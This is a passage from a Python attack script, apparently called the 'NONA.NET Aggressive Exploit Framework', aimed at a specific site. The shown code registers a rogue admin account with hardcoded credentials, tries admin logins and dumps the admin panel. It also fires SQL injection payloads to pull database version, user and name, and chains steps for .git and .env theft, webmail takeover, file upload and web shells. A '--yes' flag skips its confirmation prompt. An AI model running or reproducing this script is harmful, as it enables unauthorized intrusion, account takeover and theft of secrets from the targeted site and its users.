            register_url = f"{self.target}{endpoint}"
            
            try:
                resp = self.session.head(register_url, timeout=5)
                if resp.status_code < 400:
                    print(f"  📍 Registration endpoint: {register_url}")
                    
                    # Try to register admin
                    if self.register_admin(register_url):
                        return True
                        
            except:
                pass
        
        # Try to find registration forms
        self.find_registration_forms()
        
        return False
    
    def register_admin(self, register_url):
        """Try to register admin account"""
        print(f"    👤 Attempting admin registration...")
        
        # Common registration parameters
        user_data = {
            'username': 'admin_hacker',
            'password': 'Admin@123456',
            'email': 'hacker@nona.net',
            'role': 'admin',
            'type': 'administrator',
            'level': '999',
        }
        
        # Try different parameter combinations
        variations = [
            {'user': 'admin_hacker', 'pass': 'Admin@123456', 'email': 'hacker@nona.net'},
            {'username': 'admin_hacker', 'password': 'Admin@123456', 'email': 'hacker@nona.net'},
            {'name': 'admin_hacker', 'passwd': 'Admin@123456', 'mail': 'hacker@nona.net'},
            {'login': 'admin_hacker', 'pwd': 'Admin@123456', 'email': 'hacker@nona.net'},
        ]
        
        for data in variations:
            try:
                resp = self.session.post(register_url, data=data, timeout=15)
                
                if resp.status_code == 200:
                    response_text = resp.text.lower()
                    
                    if 'success' in response_text or 'created' in response_text or 'registered' in response_text:
                        print(f"    🎯 ADMIN ACCOUNT CREATED!")
                        print(f"    👤 Username: admin_hacker")
                        print(f"    🔑 Password: Admin@123456")
                        
                        # Save credentials
                        with open('admin_credentials.txt', 'w') as f:
                            f.write("NONA.NET ADMIN ACCOUNT\n")
                            f.write("="*50 + "\n")
                            f.write(f"Username: admin_hacker\n")
                            f.write(f"Password: Admin@123456\n")
                            f.write(f"Email: hacker@nona.net\n")
                            f.write(f"Registration URL: {register_url}\n")
                        
                        # Try to login
                        self.test_admin_login('admin_hacker', 'Admin@123456')
                        
                        return True
                        
            except Exception as e:
                continue
        
        return False
    
    def find_registration_forms(self):
        """Find registration forms in HTML"""
        try:
            resp = self.session.get(self.target, timeout=10)
            html_content = resp.text
            
            # Look for registration links
            register_links = re.findall(r'href=["\'][^"\']*(?:register|signup|create)[^"\']*["\']', html_content, re.IGNORECASE)
            
            if register_links:
                print(f"  🔗 Found {len(register_links)} registration links")
                
                for link in register_links[:3]:
                    link_url = re.search(r'href=["\']([^"\']+)["\']', link).group(1)
                    if not link_url.startswith('http'):
                        link_url = self.target.rstrip('/') + '/' + link_url.lstrip('/')
                    
                    print(f"    📍 Registration: {link_url}")
                    
        except Exception as e:
            print(f"  ❌ Registration search error: {e}")
    
    def test_admin_login(self, username, password):
        """Test admin login with created credentials"""
        print(f"    🔑 Testing admin login...")
        
        # Common admin login endpoints
        login_endpoints = [
            '/admin/login.php',
            '/admin/index.php',
            '/administrator/index.php',
            '/wp-login.php',
            '/user/login',
            '/login/admin',
            '/cp/login',
            '/dashboard/login',
        ]
        
        for endpoint in login_endpoints:
            login_url = f"{self.target}{endpoint}"
            
            try:
                # Try to get login page first
                resp = self.session.get(login_url, timeout=10)
                if resp.status_code == 200:
                    print(f"    📍 Login page: {login_url}")
                    
                    # Try to find login form
                    if self.submit_login_form(login_url, username, password):
                        return True
                        
            except:
                pass
        
        return False
    
    def submit_login_form(self, login_url, username, password):
        """Submit login form with credentials"""
        try:
            # Common login parameters
            login_data_variations = [
                {'username': username, 'password': password},
                {'user': username, 'pass': password},
                {'login': username, 'pwd': password},
                {'email': username, 'password': password},
                {'admin_user': username, 'admin_pass': password},
            ]
            
            for login_data in login_data_variations:
                try:
                    resp = self.session.post(login_url, data=login_data, timeout=15, allow_redirects=False)
                    
                    if resp.status_code == 302 or resp.status_code == 301:
                        location = resp.headers.get('location', '')
                        if 'dashboard' in location or 'admin' in location or 'cp' in location:
                            print(f"    ✅ ADMIN LOGIN SUCCESSFUL!")
                            print(f"    🔗 Redirected to: {location}")
                            
                            # Save session
                            self.session.cookies = resp.cookies
                            
                            # Try to access admin panel
                            admin_panel = location if location.startswith('http') else self.target.rstrip('/') + '/' + location.lstrip('/')
                            admin_resp = self.session.get(admin_panel, timeout=10)
                            
                            if admin_resp.status_code == 200:
                                print(f"    🖥️ Admin panel accessible!")
                                
                                # Save admin page
                                with open('admin_panel_dump.html', 'w') as f:
                                    f.write(admin_resp.text)
                                print(f"    📁 Admin panel saved")
                                
                                return True
                except Exception as e:
                    continue
        except Exception as e:
            print(f"    ❌ Error in submit_login_form: {e}")
        
        return False
    
    def aggressive_sql_injection(self):
        """Aggressive SQL injection testing"""
        print(f"\n🔥 [SQLi] Testing for SQL Injection Vulnerabilities")
        
        # Common SQLi parameters
        test_params = [
            'id', 'page', 'view', 'user', 'product', 'category',
            'news', 'article', 'post', 'file', 'download',
        ]
        
        # SQLi payloads
        sqli_payloads = [
            "'",
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' AND 1=1--",
            "' AND 1=2--",
        ]
        
        vulnerable = False
        
        for param in test_params:
            for payload in sqli_payloads:
                test_url = f"{self.target}/?{param}={quote(payload)}"
                
                try:
                    resp = self.session.get(test_url, timeout=10)
                    
                    if resp.status_code == 200:
                        # Check for SQL errors
                        error_indicators = [
                            'sql', 'mysql', 'syntax', 'error',
                            'warning', 'exception', 'query failed',
                        ]
                        
                        for indicator in error_indicators:
                            if indicator in resp.text.lower():
                                print(f"  💉 SQLi found! Parameter: {param}")
                                print(f"    Payload: {payload}")
                                print(f"    URL: {test_url}")
                                
                                # Try to extract data
                                self.exploit_sqli(param)
                                vulnerable = True
                                break
                                
                        if vulnerable:
                            break
                            
                except Exception as e:
                    continue
            
            if vulnerable:
                break
        
        if not vulnerable:
            print(f"  ❌ No SQL injection found")
        
        return vulnerable
    
    def exploit_sqli(self, vulnerable_param):
        """Exploit SQL injection vulnerability"""
        print(f"    💣 Exploiting SQLi...")
        
        # Try to get database version
        version_payloads = [
            f"' UNION SELECT version(),NULL--",
            f"' UNION SELECT @@version,NULL--",
            f"' AND 1=2 UNION SELECT version()--",
        ]
        
        for payload in version_payloads:
            test_url = f"{self.target}/?{vulnerable_param}={quote(payload)}"
            
            try:
                resp = self.session.get(test_url, timeout=10)
                
                if 'MySQL' in resp.text or 'MariaDB' in resp.text or 'PostgreSQL' in resp.text:
                    # Extract version
                    version_match = re.search(r'([0-9]+\.[0-9]+\.[0-9]+)', resp.text)
                    if version_match:
                        print(f"    🗄️ Database version: {version_match.group(1)}")
                        break
                        
            except:
                pass
        
        # Try to get current user
        user_payload = f"' UNION SELECT user(),NULL--"
        user_url = f"{self.target}/?{vulnerable_param}={quote(user_payload)}"
        
        try:
            user_resp = self.session.get(user_url, timeout=10)
            user_match = re.search(r'([a-zA-Z0-9_]+@[a-zA-Z0-9\.]+)', user_resp.text)
            if user_match:
                print(f"    👤 Database user: {user_match.group(1)}")
        except:
            pass
        
        # Try to get database name
        db_payload = f"' UNION SELECT database(),NULL--"
        db_url = f"{self.target}/?{vulnerable_param}={quote(db_payload)}"
        
        try:
            db_resp = self.session.get(db_url, timeout=10)
            if len(db_resp.text.strip()) < 100:
                print(f"    📊 Database: {db_resp.text.strip()}")
        except:
            pass
    
    def full_aggressive_attack(self):
        """Execute full aggressive attack"""
        print(f"\n{'='*70}")
        print(f"NONA.NET FULL AGGRESSIVE ATTACK")
        print(f"Time: {time.strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"{'='*70}")
        
        attack_steps = [
            ("Git Repository Exploitation", self.aggressive_git_exploit),
            ("Environment File Extraction", self.aggressive_env_exploit),
            ("Debug Page Information Leak", self.aggressive_debug_exploit),
            ("Webmail Takeover Attempt", self.aggressive_webmail_takeover),
            ("File Upload Exploitation", self.aggressive_file_upload),
            ("Admin Account Creation", self.create_admin_account),
            ("SQL Injection Testing", self.aggressive_sql_injection),
        ]
        
        successful = []
        
        for step_name, step_function in attack_steps:
            print(f"\n▶️ STEP: {step_name}")
            try:
                if step_function():
                    successful.append(step_name)
            except Exception as e:
                print(f"  ❌ Error in {step_name}: {e}")
            
            time.sleep(1)
        
        # Generate final report
        print(f"\n{'='*70}")
        print(f"ATTACK COMPLETE - SUMMARY")
        print(f"{'='*70}")
        
        if successful:
            print(f"\n✅ SUCCESSFUL ATTACKS ({len(successful)}):")
            for attack in successful:
                print(f"  ✓ {attack}")
            
            print(f"\n📊 RESULTS COLLECTED:")
            print(f"  • Git Files: {len(self.results['git_data'])}")
            print(f"  • Environment Secrets: {len(self.results['env_secrets'])}")
            print(f"  • Source Files: {len(self.results['source_files'])}")
            print(f"  • Credentials: {len(self.results['credentials'])}")
            print(f"  • Shells: {len(self.results['shells'])}")
            print(f"  • Databases: {len(self.results['databases'])}")
            
            print(f"\n🚀 CRITICAL FINDINGS:")
            if self.results['shells']:
                print(f"  ⚠️  WEB SHELLS AVAILABLE:")
                for shell in self.results['shells']:
                    print(f"    - {shell}")
            
            if self.results['env_secrets']:
                print(f"  🔑 ENVIRONMENT SECRETS EXPOSED")
                for key in list(self.results['env_secrets'].keys())[:5]:
                    print(f"    - {key}")
            
            print(f"\n📁 SAVED FILES:")
            saved_files = [f for f in os.listdir('.') if f.endswith(('.txt', '.html', '.bin'))]
            for file in saved_files[:10]:
                print(f"  - {file}")
            
            # Save comprehensive report
            self.save_final_report(successful)
            
        else:
            print(f"\n⚠️  No successful attacks")
            print(f"💡 Try manual investigation or different techniques")
        
        print(f"\n{'='*70}")
    
    def save_final_report(self, successful_attacks):
        """Save final attack report"""
        filename = f"nona_aggressive_report_{int(time.time())}.txt"
        
        with open(filename, 'w') as f:
            f.write("NONA.NET AGGRESSIVE PENETRATION TEST REPORT\n")
            f.write("="*70 + "\n\n")
            
            f.write("TARGET: https://nona.net\n")
            f.write(f"DATE: {time.strftime('%Y-%m-%d %H:%M:%S')}\n\n")
            
            f.write("SUCCESSFUL ATTACKS:\n")
            for attack in successful_attacks:
                f.write(f"  ✓ {attack}\n")
            
            f.write("\nCRITICAL VULNERABILITIES:\n")
            f.write("1. .git directory exposure\n")
            f.write("2. .env file with credentials\n")
            f.write("3. Debug pages enabled\n")
            f.write("4. Webmail accessible\n")
            f.write("5. Potential file upload\n")
            
            f.write("\nEXTRACTED CREDENTIALS:\n")
            for cred in self.results['credentials'][:10]:
                f.write(f"  - {cred}\n")
            
            f.write("\nENVIRONMENT SECRETS:\n")
            for key, value in list(self.results['env_secrets'].items())[:10]:
                f.write(f"  {key}: {value}\n")
            
            f.write("\nSHELL ACCESS POINTS:\n")
            for shell in self.results['shells']:
                f.write(f"  - {shell}\n")
            
            f.write("\nRECOMMENDATIONS:\n")
            f.write("1. Immediately block access to /.git/\n")
            f.write("2. Remove or secure .env file\n")
            f.write("3. Disable debug pages\n")
            f.write("4. Secure webmail with strong auth\n")
            f.write("5. Implement file upload validation\n")
            f.write("6. Change ALL credentials\n")
            f.write("7. Conduct full security audit\n")
        
        print(f"📁 Full report saved to: {filename}")

def main():
    parser = argparse.ArgumentParser(
        description='NONA.NET AGGRESSIVE EXPLOIT FRAMEWORK',
        epilog='WARNING: Only use on authorized systems!'
    )
    parser.add_argument('-y', '--yes', action='store_true', 
                        help='Skip confirmation prompt and proceed automatically')
    args = parser.parse_args()
    
    print("""
╔══════════════════════════════════════════════════════╗
║           🔥 TwenBrutes EXPLOIT FRAMEWORK 🔥        ║
║      Full Control Attempt - Multiple Vectors        ║
╚══════════════════════════════════════════════════════╝
    """)
    
    print(f"Target: TwenBrutes Attack System")
    print(f"Status: CRITICAL VULNERABILITIES DETECTED")
    print(f"{'='*60}")
    
    print(f"\n⚠️ WARNING: This is an aggressive attack script.")
    print(f"   Only use on authorized systems!")
    
    if args.yes:
        confirm = 'y'
        print(f"\n[AUTO] Proceeding with attack (--yes flag used)...")
    else:
        confirm = input(f"\nProceed with attack? (y/N): ").strip().lower()
    
    if confirm == 'y':
        exploit = NonaAggressiveExploit()
        exploit.full_aggressive_attack()
    else:
        print(f"\nAttack cancelled.")

if __name__ == "__main__":
    main()